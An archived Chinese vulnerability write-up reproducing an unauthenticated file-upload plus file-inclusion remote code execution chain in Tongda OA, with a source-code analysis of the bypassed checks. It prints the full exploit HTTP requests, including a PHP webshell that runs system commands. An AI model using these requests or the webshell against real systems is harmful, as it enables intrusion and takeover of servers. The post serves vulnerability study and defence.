---
title: 通达OA文件上传&文件包含导致RCE复现
author: vuln
blog_name: Ca1s1'Blog
blog_url: https://vuln.top/
source_url: https://vuln.top/posts/tongdaoarce
published_at: '2019-10-15'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- ctf
- rce
summary: 漏洞复现
license: 版权归原作者所有
content_hash: sha256:30470cb9ab3cc6bfaaa9489abac9cc56cbe8c3db99a2833e353c230624f90f47
---

> **原文标题**：通达OA文件上传&文件包含导致RCE复现
> **作者 / 博客**：vuln（[Ca1s1'Blog](https://vuln.top/)）
> **原文链接**：<https://vuln.top/posts/tongdaoarce>
> **发布日期**：2019-10-15 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# **漏洞复现**[⌗](#漏洞复现)

### 影响版本：[⌗](#影响版本)

```jsx
V11版
2017版
2016版
2015版
2013版
2013增强版
```

### 测试环境：[⌗](#测试环境)

```jsx
11.2.191129
```

### 漏洞复现：[⌗](#漏洞复现-1)

通过 `/ispirit/im/upload.php` 页面，未授权文件上传一个一句话文件，可获得路径和文件名。

![https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/tongda_oa_rce/Untitled.png](./images/01.webp)

```php
POST /ispirit/im/upload.php HTTP/1.1
Host: 192.168.235.7
Content-Length: 656
Cache-Control: no-cache
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.132 Safari/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarypyfBh1YB4pV8McGB
Accept: */*
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,zh-HK;q=0.8,ja;q=0.7,en;q=0.6,zh-TW;q=0.5
Cookie: PHPSESSID=123
Connection: close

------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="UPLOAD_MODE"

2
------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="P"

123
------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="DEST_UID"

1
------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="ATTACHMENT"; filename="jpg"
Content-Type: image/jpeg

<?php
$command=$_POST['cmd'];
$wsh = new COM('WScript.shell');
$exec = $wsh->exec("cmd /c ".$command);
$stdout = $exec->StdOut();
$stroutput = $stdout->ReadAll();
echo $stroutput;
?>
------WebKitFormBoundarypyfBh1YB4pV8McGB--
```

`/ispirit/interface/gateway.php` 存在文件包含漏洞，包含刚刚所上传的文件（`/general/../../attach/im/` 为默认路径，`2012/969649651.jpg` 为上图获得的文件名和目录名），包含文件从而执行命令。

![https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/tongda_oa_rce/Untitled 1.png](./images/02.webp)

```php
POST /ispirit/interface/gateway.php HTTP/1.1
Host: 192.168.235.7
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/84.0.4147.105 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: PHPSESSID=v73r3edjd8hk4n6vuiuv3itsp5; KEY_RANDOMDATA=2283
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 66

json={"url":"/general/../../attach/im/2012/969649651.jpg"}&cmd=dir
```

### 漏洞分析：[⌗](#漏洞分析)

直接打开php源码头部，带有Zend关键字。

![https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/tongda_oa_rce/Untitled%202.png](./images/03.webp)

通过Zend在线解密php代码<http://dezend.qiling.org/free/>

查看第4行至13行，`p`参数不为空即可绕过身份验证。

![https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/tongda_oa_rce/Untitled%203.png](./images/04.webp)

如下图`DEST_UID` 参数不为0，即可进入`inc/utility_file.php`中的`upload`函数

![https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/tongda_oa_rce/Untitled%204.png](./images/05.webp)

如下图upload函数，会进入is_uploadable函数验证后缀是否为php

![https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/tongda_oa_rce/Untitled%205.png](./images/06.webp)

如下验证是否为php后缀，可通过php.绕过验证，但是默认不存储在wwwroot中，所以没用

![https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/tongda_oa_rce/Untitled%206.png](./images/07.webp)

构造文件上传poc，`p`不为空，`upload_mode`为2，`DEST_UID`不为0，文件名参数为`ATTACHMENT`

```php
POST /ispirit/im/upload.php HTTP/1.1
Host: 192.168.235.7
Content-Length: 656
Cache-Control: no-cache
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.132 Safari/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarypyfBh1YB4pV8McGB
Accept: */*
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,zh-HK;q=0.8,ja;q=0.7,en;q=0.6,zh-TW;q=0.5
Cookie: PHPSESSID=123
Connection: close

------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="UPLOAD_MODE"

2
------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="P"

123
------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="DEST_UID"

1
------WebKitFormBoundarypyfBh1YB4pV8McGB
Content-Disposition: form-data; name="ATTACHMENT"; filename="jpg"
Content-Type: image/jpeg

<?php
$command=$_POST['cmd'];
$wsh = new COM('WScript.shell');
$exec = $wsh->exec("cmd /c ".$command);
$stdout = $exec->StdOut();
$stroutput = $stdout->ReadAll();
echo $stroutput;
?>
------WebKitFormBoundarypyfBh1YB4pV8McGB--
```

`/ispirit/interface/gateway.php` 存在文件包含漏洞

`p`为空即可绕过身份认证，如下可知，可从json中获取url参数的值

![https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/tongda_oa_rce/Untitled%207.png](./images/08.webp)

如下38行需校验传递参数中是否包含`general/、ispirit/、module/` ，如果包含url参数的值即可执行include_once，从而文件包含

![https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/tongda_oa_rce/Untitled%208.png](./images/09.webp)

如下图，成功成功文件包含并代码执行

![https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/20210110/tongda_oa_rce/Untitled%209.png](./images/10.webp)

> 网上有很多复现的文章，但是如果是为了学习的话最好还是自己通读一边代码。
